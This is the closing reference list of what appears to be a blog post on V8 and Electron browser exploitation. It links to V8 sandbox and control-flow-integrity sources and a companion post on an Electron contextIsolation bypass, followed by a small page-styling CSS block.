- [V8 code pointer table (src/sandbox/code-pointer-table.h)](https://chromium.googlesource.com/v8/v8/+/refs/heads/main/src/sandbox/code-pointer-table.h)
- [Control-flow Integrity in V8](https://v8.dev/blog/control-flow-integrity)
- [Bypassing Electron contextIsolation from a compromised renderer](https://p3rr0x.github.io/browser-exploitation/electron/2026/12/21/electron-contextisolation-bypass.html): the companion post, which starts from the code execution obtained here.
<style>
.post-content table { display: block; overflow-x: auto; }
.post-content p, .post-content li { overflow-wrap: anywhere; }
</style>
